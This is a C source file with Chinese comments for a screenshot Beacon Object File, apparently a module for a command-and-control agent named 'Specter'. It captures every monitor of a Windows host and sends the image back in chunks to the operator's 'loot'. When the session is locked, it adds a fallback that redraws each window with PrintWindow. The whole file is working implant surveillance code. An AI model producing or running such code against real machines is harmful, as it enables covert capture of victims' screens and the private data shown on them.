/*
 * screenshot.c —— 2510 截图 BOF（仅 Windows / Specter 加载）
 *
 * 为什么要有这支 BOF：2510 / 2600 / 2610 这类「跑一次拿一份结果」的命令搬进
 * BOF 后，agent 主循环只负责收发，平台 API 放进可替换的 .o 里；换抓屏方式、
 * 加多屏裁剪都不用重编 agent。
 *
 * 入口：void go(char *args, int len)
 *   截图没有参数，入参一律忽略（脚本页的 inline-execute 仍会塞一个空 params）。
 *   出参直接复用 2510 原生响应格式，小端：
 *     成功: [success=1 u32][len u32][BMP 全文件字节]
 *     失败: [success=0 u32][reason_len u32][reason utf8][error_code u32]
 *   这样 core 侧 dispatch/screenshot.rs 的解码器一行都不用改：分片重组出来的
 *   字节直接喂给原生 handle_screenshot_callback，落 loot、广播、终态行全部复用。
 *
 * 为什么这里自己拼 BMP 头：core 只按字节嗅探容器格式（ImageFormat::sniff），
 * 需要的是一个完整的 BMP 文件（14 字节文件头 + 40 位信息头 + 像素），
 * 而不是裸 DIB 像素。头字段全部按小端手写，不依赖结构体打包规则。
 *
 * 阻塞说明：抓屏是一次性同步调用，但整张图要切成很多片回传，每片前都查
 * SlJobStopRequested()，操作员点停止可立刻中断，不用等 25 MB 传完。
 *
 * 注意：这里刻意不用 malloc / memcpy / memset 等 CRT 函数。BOF 加载器只从
 * ntdll / kernel32 / gdi32 / user32 里按名字解析导入，msvcrt 不在列表里；
 * 一旦编译器把循环优化成 memcpy 调用，就会变成 missing symbol，整支 BOF 加载
 * 失败。所以内存一律 GlobalAlloc / GlobalFree，整块拷贝用 __movsb（内联
 * rep movsb 指令，零依赖），结构体也逐个字段赋值，不做整体清零。
 */

#include <windows.h>
#include <stdint.h>
#include <intrin.h>

/* 本项目桥接导出，由 Specter 的 coffeeldr 按 __imp_ 前缀解析。
 * len 用 uintptr_t 与 Rust 侧 usize 对齐（见 beacon_api.rs 的 sl_emit_chunk）。 */
__declspec(dllimport) int32_t SlEmitChunk(uint32_t kind, uint32_t seq, uint32_t total,
                                          const void *buf, uintptr_t len);
__declspec(dllimport) int32_t SlJobStopRequested(void);

/* 分片种类 = 2510 命令号，core 侧按这个值路由到截图解码器。 */
#define SCREENSHOT_CHUNK_KIND 2510u

/* 单条回调承载的字节数：与剪贴板 BOF 保持一致，32 KiB 足够小，
 * 不会让传输循环一次卡太久，也让 core 的重组表不至于瞬间吃到 25 MB。 */
#define SCREENSHOT_CHUNK_BYTES (32u * 1024u)

/* BMP 文件头固定 14 字节：2 类型 + 4 文件大小 + 2 保留 + 2 保留 + 4 像素偏移。 */
#define BMP_FILE_HEADER_SIZE 14u

/* BITMAPINFOHEADER 固定 40 字节。 */
#define BMP_INFO_HEADER_SIZE 40u

/* 像素数据起点，同时也是 bfOffBits 的取值。 */
#define BMP_PIXELS_OFFSET (BMP_FILE_HEADER_SIZE + BMP_INFO_HEADER_SIZE)

/* 24 位真彩：每像素 3 字节，行按 4 字节对齐。 */
#define BMP_BITS_PER_PIXEL 24u

/* 与 2510 原生响应的 success 字段取值一致。 */
#define SCREENSHOT_SUCCESS 1u
#define SCREENSHOT_FAILURE 0u

/* 失败原因里最多带多少字节的说明文字；本文件里的原因都是短字面量，
 * 这个上限只是防越界，不参与业务判断。 */
#define SCREENSHOT_REASON_MAX 256u

/* PrintWindow 的第二参数标志：要求窗口把 DWM 合成后的完整内容画到位图上，
 * 取值 0x2（PW_RENDERFULLCONTENT，Win8.1 起可用）。不带这个标志时窗口常只
 * 返回一块空白，锁屏兜底就失去意义。 */
#define PW_RENDERFULLCONTENT_FLAG 0x2u

/* 黑屏抽样的网格边长：16x16 = 256 个采样点，足够区分「真空屏」和
 * 「深色壁纸」。采样是纯内存读，256 次读的开销在微秒级。 */
#define SCREEN_BLACK_SAMPLE_GRID 16

/* 逐窗合成时最多收集多少个可见顶层窗口。超过上限的部分丢弃而不是扩容：
 * BOF 没有堆管理器，静态数组最省事，256 个窗口已经覆盖任何真实桌面。 */
#define COMPOSITE_MAX_WINDOWS 256

/* 逐窗合成用的临时表：.bss 由加载器每次执行前零初始化，
 * 所以只需要重置 g_window_count，不必手动清数组。 */
static HWND g_windows[COMPOSITE_MAX_WINDOWS];
static int g_window_count;

static void write_u16_le(unsigned char *p, uint32_t value)
{
    p[0] = (unsigned char)(value & 0xFFu);
    p[1] = (unsigned char)((value >> 8) & 0xFFu);
}

static void write_u32_le(unsigned char *p, uint32_t value)
{
    p[0] = (unsigned char)(value & 0xFFu);
    p[1] = (unsigned char)((value >> 8) & 0xFFu);
    p[2] = (unsigned char)((value >> 16) & 0xFFu);
    p[3] = (unsigned char)((value >> 24) & 0xFFu);
}

static size_t ascii_len(const char *text)
{
    size_t n = 0;
    while (text[n] != '\0' && n < (size_t)SCREENSHOT_REASON_MAX) {
        n++;
    }
    return n;
}

/* 把一段字节按 32 KiB 切片经 SlEmitChunk 送回 agent。
 * 中途被要求停止时直接放弃剩余片；core 侧 30 秒收不齐会丢弃该请求。 */
static void emit_bytes(const unsigned char *buf, size_t total_len)
{
    size_t chunk = (size_t)SCREENSHOT_CHUNK_BYTES;
    uint32_t total = (uint32_t)((total_len + chunk - 1) / chunk);
    if (total == 0) {
        /* 理论不会发生（最小响应也有 8 字节头），留着防 0 片死等。 */
        total = 1;
    }
    for (uint32_t seq = 0; seq < total; seq++) {
        if (SlJobStopRequested() != 0) {
            return;
        }
        size_t offset = (size_t)seq * chunk;
        size_t remain = total_len > offset ? total_len - offset : 0;
        size_t piece = remain > chunk ? chunk : remain;
        if (SlEmitChunk(SCREENSHOT_CHUNK_KIND, seq, total, buf + offset, (uintptr_t)piece) != 0) {
            return;
        }
    }
}

/* 构造失败响应 [0][len][reason][code] 并发送。
 * error_code 直接取调用点的 GetLastError()，core 会把它翻成可读名字。 */
static void emit_failure(const char *reason, uint32_t error_code)
{
    size_t reason_len = ascii_len(reason);
    size_t header_len = 4u + 4u;                 /* success + reason_len */
    size_t total_len = header_len + reason_len + 4u; /* + error_code */

    unsigned char *buf = (unsigned char *)GlobalAlloc(GMEM_FIXED, total_len);
    if (buf == NULL) {
        return;
    }

    write_u32_le(buf, SCREENSHOT_FAILURE);
    write_u32_le(buf + 4, (uint32_t)reason_len);
    __movsb(buf + header_len, (const unsigned char *)reason, reason_len);
    write_u32_le(buf + header_len + reason_len, error_code);

    emit_bytes(buf, total_len);
    GlobalFree(buf);
}

/* 构造成功响应 [1][len][BMP] 并发送；BMP 缓冲区由调用方负责释放。 */
static void emit_bmp(const unsigned char *bmp, size_t bmp_len)
{
    size_t total_len = 8u + bmp_len;
    unsigned char *buf = (unsigned char *)GlobalAlloc(GMEM_FIXED, total_len);
    if (buf == NULL) {
        emit_failure("分配发送缓冲区失败", (uint32_t)GetLastError());
        return;
    }

    write_u32_le(buf, SCREENSHOT_SUCCESS);
    write_u32_le(buf + 4, (uint32_t)bmp_len);
    __movsb(buf + 8, bmp, bmp_len);

    emit_bytes(buf, total_len);
    GlobalFree(buf);
}

/* 判断抓到的整屏是否全黑。
 *
 * 为什么需要它：会话被锁、远程桌面断开、或显示器休眠时，桌面合成器停止
 * 出帧，BitBlt 只能拿到一块全 0 的位图。此时逐窗调用 PrintWindow 仍能把
 * 各窗口自己的客户区内容画出来，拼接起来就是「最后一次可见画面」。
 *
 * 只抽样不逐像素：全屏逐像素比较在 4K 上要读 25 MB，抽样 256 点足够可靠
 * ——只要有一个点非黑就按正常桌面走原路径。
 * bits 是 24bpp 自下而上的 DIB 像素区，行首在底部，所以 y 要翻过来算。 */
static int screen_is_black(const unsigned char *bits, uint32_t row_stride, int width, int height)
{
    if (bits == NULL) { return 0; }
    for (int gy = 0; gy < SCREEN_BLACK_SAMPLE_GRID; gy++) {
        int y = (height - 1) * gy / (SCREEN_BLACK_SAMPLE_GRID - 1);
        const unsigned char *row = bits + (size_t)(height - 1 - y) * (size_t)row_stride;
        for (int gx = 0; gx < SCREEN_BLACK_SAMPLE_GRID; gx++) {
            int x = (width - 1) * gx / (SCREEN_BLACK_SAMPLE_GRID - 1);
            const unsigned char *px = row + (size_t)x * 3u;
            if (px[0] != 0u || px[1] != 0u || px[2] != 0u) { return 0; }
        }
    }
    return 1;
}

/* EnumWindows 回调：只收「可见且尺寸为正」的顶层窗口。
 * 返回 FALSE 会中止枚举，所以收集满上限时必须返回 FALSE 停手；返回 TRUE
 * 表示继续看下一个窗口。 */
static BOOL CALLBACK collect_visible_window(HWND hwnd, LPARAM lparam)
{
    (void)lparam;
    if (g_window_count >= (int)COMPOSITE_MAX_WINDOWS) { return FALSE; }
    if (IsWindowVisible(hwnd) == 0) { return TRUE; }
    RECT rect;
    if (GetWindowRect(hwnd, &rect) == 0) { return TRUE; }
    if (rect.right <= rect.left || rect.bottom <= rect.top) { return TRUE; }
    g_windows[g_window_count] = hwnd;
    g_window_count++;
    return TRUE;
}

/* 全黑帧兜底：清黑画布后按 Z 序倒着逐窗 PrintWindow，再贴回各自屏幕位置。
 *
 * 为什么倒序：EnumWindows 按从上到下的 Z 序返回，先画最底层、最后画最顶层，
 * 上层窗口自然覆盖下层，得到正确的层叠关系。
 *
 * 坐标换算：窗口矩形是屏幕坐标，画布是虚拟屏坐标（原点可能是负的），
 * 所以目标位置要减去虚拟屏原点；负坐标或越界部分裁剪掉，只贴可见区域。
 *
 * 返回值是成功贴上的窗口数；0 表示没有可画内容，调用方保持原（黑）帧即可。 */
static int composite_visible_windows(HDC target, int width, int height, int origin_x, int origin_y)
{
    g_window_count = 0;
    PatBlt(target, 0, 0, width, height, BLACKNESS);
    EnumWindows(collect_visible_window, 0);

    int painted = 0;
    for (int i = g_window_count - 1; i >= 0; i--) {
        HWND hwnd = g_windows[i];
        RECT rect;
        if (GetWindowRect(hwnd, &rect) == 0) { continue; }
        int window_width = rect.right - rect.left;
        int window_height = rect.bottom - rect.top;
        if (window_width <= 0 || window_height <= 0) { continue; }

        HDC window_dc = CreateCompatibleDC(target);
        if (window_dc == NULL) { continue; }
        HBITMAP window_bitmap = CreateCompatibleBitmap(target, window_width, window_height);
        if (window_bitmap == NULL) { DeleteDC(window_dc); continue; }
        HGDIOBJ old_obj = SelectObject(window_dc, window_bitmap);
        if (old_obj == NULL || old_obj == (HGDIOBJ)(INT_PTR)-1) {
            DeleteObject(window_bitmap);
            DeleteDC(window_dc);
            continue;
        }

        /* PrintWindow 失败（受保护进程、跨会话窗口）时这块保持黑，
         * 不影响其它窗口，也不整帧报错。 */
        if (PrintWindow(hwnd, window_dc, PW_RENDERFULLCONTENT_FLAG) != 0) {
            int dest_x = rect.left - origin_x;
            int dest_y = rect.top - origin_y;
            int src_x = 0;
            int src_y = 0;
            int copy_width = window_width;
            int copy_height = window_height;
            if (dest_x < 0) { src_x = -dest_x; copy_width -= src_x; dest_x = 0; }
            if (dest_y < 0) { src_y = -dest_y; copy_height -= src_y; dest_y = 0; }
            if (dest_x + copy_width > width) { copy_width = width - dest_x; }
            if (dest_y + copy_height > height) { copy_height = height - dest_y; }
            if (copy_width > 0 && copy_height > 0) {
                if (BitBlt(target, dest_x, dest_y, copy_width, copy_height,
                           window_dc, src_x, src_y, SRCCOPY) != 0) {
                    painted++;
                }
            }
        }

        SelectObject(window_dc, old_obj);
        DeleteObject(window_bitmap);
        DeleteDC(window_dc);
    }
    return painted;
}

/* 抓整块虚拟屏幕并回传 BMP。几何口径与 Specter 原生 capture_screenshot 一致：
 * 用虚拟屏（全部显示器合并）而不是主显示器，否则多屏机器只能拍到一角。 */
static void capture_and_emit(void)
{
    int origin_x = GetSystemMetrics(SM_XVIRTUALSCREEN);
    int origin_y = GetSystemMetrics(SM_YVIRTUALSCREEN);
    int width = GetSystemMetrics(SM_CXVIRTUALSCREEN);
    int height = GetSystemMetrics(SM_CYVIRTUALSCREEN);
    if (width <= 0 || height <= 0) {
        emit_failure("虚拟屏幕尺寸无效", (uint32_t)GetLastError());
        return;
    }

    HDC screen_dc = GetDC(NULL);
    if (screen_dc == NULL) {
        emit_failure("GetDC(NULL) 失败", (uint32_t)GetLastError());
        return;
    }

    HDC mem_dc = CreateCompatibleDC(screen_dc);
    if (mem_dc == NULL) {
        uint32_t err = (uint32_t)GetLastError();
        ReleaseDC(NULL, screen_dc);
        emit_failure("CreateCompatibleDC 失败", err);
        return;
    }

    /* 行宽按 4 字节对齐：(24 * width + 31) & ~31 再除以 8。 */
    uint32_t row_stride = ((BMP_BITS_PER_PIXEL * (uint32_t)width + 31u) & ~31u) / 8u;
    uint32_t pixel_bytes = row_stride * (uint32_t)height;
    uint32_t bmp_size = BMP_PIXELS_OFFSET + pixel_bytes;

    /* 逐个字段赋值而不是整体清零：结构体整体初始化在 /O2 下可能被编译器
     * 换成 memset 调用，那就会引入 CRT 依赖。 */
    BITMAPINFO bmi;
    bmi.bmiHeader.biSize = BMP_INFO_HEADER_SIZE;
    bmi.bmiHeader.biWidth = width;
    bmi.bmiHeader.biHeight = height;
    bmi.bmiHeader.biPlanes = 1;
    bmi.bmiHeader.biBitCount = BMP_BITS_PER_PIXEL;
    bmi.bmiHeader.biCompression = BI_RGB;
    bmi.bmiHeader.biSizeImage = pixel_bytes;
    bmi.bmiHeader.biXPelsPerMeter = 0;
    bmi.bmiHeader.biYPelsPerMeter = 0;
    bmi.bmiHeader.biClrUsed = 0;
    bmi.bmiHeader.biClrImportant = 0;

    void *bits = NULL;
    HBITMAP bitmap = CreateDIBSection(screen_dc, &bmi, DIB_RGB_COLORS, &bits, NULL, 0);
    if (bitmap == NULL || bits == NULL) {
        uint32_t err = (uint32_t)GetLastError();
        if (bitmap != NULL) {
            DeleteObject(bitmap);
        }
        DeleteDC(mem_dc);
        ReleaseDC(NULL, screen_dc);
        emit_failure("CreateDIBSection 失败", err);
        return;
    }

    /* SelectObject 失败时返回 HGDI_ERROR（(HGDIOBJ)-1），NULL 只在选区类对象时出现，
     * 两种都按失败处理，避免后面 BitBlt 往错误画布上画。 */
    HGDIOBJ old_obj = SelectObject(mem_dc, bitmap);
    if (old_obj == NULL || old_obj == (HGDIOBJ)(INT_PTR)-1) {
        uint32_t err = (uint32_t)GetLastError();
        DeleteObject(bitmap);
        DeleteDC(mem_dc);
        ReleaseDC(NULL, screen_dc);
        emit_failure("SelectObject 拒绝 DIB", err);
        return;
    }

    BOOL blt_ok = BitBlt(mem_dc, 0, 0, width, height, screen_dc, origin_x, origin_y, SRCCOPY);
    uint32_t blt_err = (uint32_t)GetLastError();

    if (blt_ok == 0) {
        /* 拷贝失败时绝不产出「只有 54 字节头」的坏 BMP：那会让 core 落一张
         * 打不开的图，比明确报错更难排查。 */
        SelectObject(mem_dc, old_obj);
        DeleteObject(bitmap);
        DeleteDC(mem_dc);
        ReleaseDC(NULL, screen_dc);
        emit_failure("BitBlt 拷贝屏幕失败", blt_err);
        return;
    }

    /* 锁屏 / 会话断开时桌面合成器停止出帧，BitBlt 只能拿到全黑。
     * 先抽样判断，只有确实全黑才走逐窗 PrintWindow 合成；正常桌面
     * 一个字节都不变，代价只是 256 次内存读取。 */
    if (screen_is_black((const unsigned char *)bits, row_stride, width, height)) {
        composite_visible_windows(mem_dc, width, height, origin_x, origin_y);
    }

    unsigned char *bmp = (unsigned char *)GlobalAlloc(GMEM_FIXED, bmp_size);
    if (bmp == NULL) {
        uint32_t err = (uint32_t)GetLastError();
        SelectObject(mem_dc, old_obj);
        DeleteObject(bitmap);
        DeleteDC(mem_dc);
        ReleaseDC(NULL, screen_dc);
        emit_failure("分配位图缓冲区失败", err);
        return;
    }

    /* BITMAPFILEHEADER（14 字节）：'B''M' / 文件总长 / 两个保留字段 / 像素偏移。 */
    bmp[0] = 'B';
    bmp[1] = 'M';
    write_u32_le(bmp + 2, bmp_size);
    write_u16_le(bmp + 6, 0);
    write_u16_le(bmp + 8, 0);
    write_u32_le(bmp + 10, BMP_PIXELS_OFFSET);

    /* BITMAPINFOHEADER（40 字节）：高度保持正值，像素自下而上存放（BMP 惯例）。 */
    write_u32_le(bmp + 14, BMP_INFO_HEADER_SIZE);
    write_u32_le(bmp + 18, (uint32_t)width);
    write_u32_le(bmp + 22, (uint32_t)height);
    write_u16_le(bmp + 26, 1);
    write_u16_le(bmp + 28, BMP_BITS_PER_PIXEL);
    write_u32_le(bmp + 30, BI_RGB);
    write_u32_le(bmp + 34, pixel_bytes);
    write_u32_le(bmp + 38, 0);
    write_u32_le(bmp + 42, 0);
    write_u32_le(bmp + 46, 0);
    write_u32_le(bmp + 50, 0);

    __movsb(bmp + BMP_PIXELS_OFFSET, (const unsigned char *)bits, pixel_bytes);

    /* 先还原旧对象再删位图，顺序反了会把正在选中的对象删掉。 */
    SelectObject(mem_dc, old_obj);
    DeleteObject(bitmap);
    DeleteDC(mem_dc);
    ReleaseDC(NULL, screen_dc);

    emit_bmp(bmp, bmp_size);
    GlobalFree(bmp);
}

void go(char *args, int len)
{
    (void)args;
    (void)len;
    capture_and_emit();
}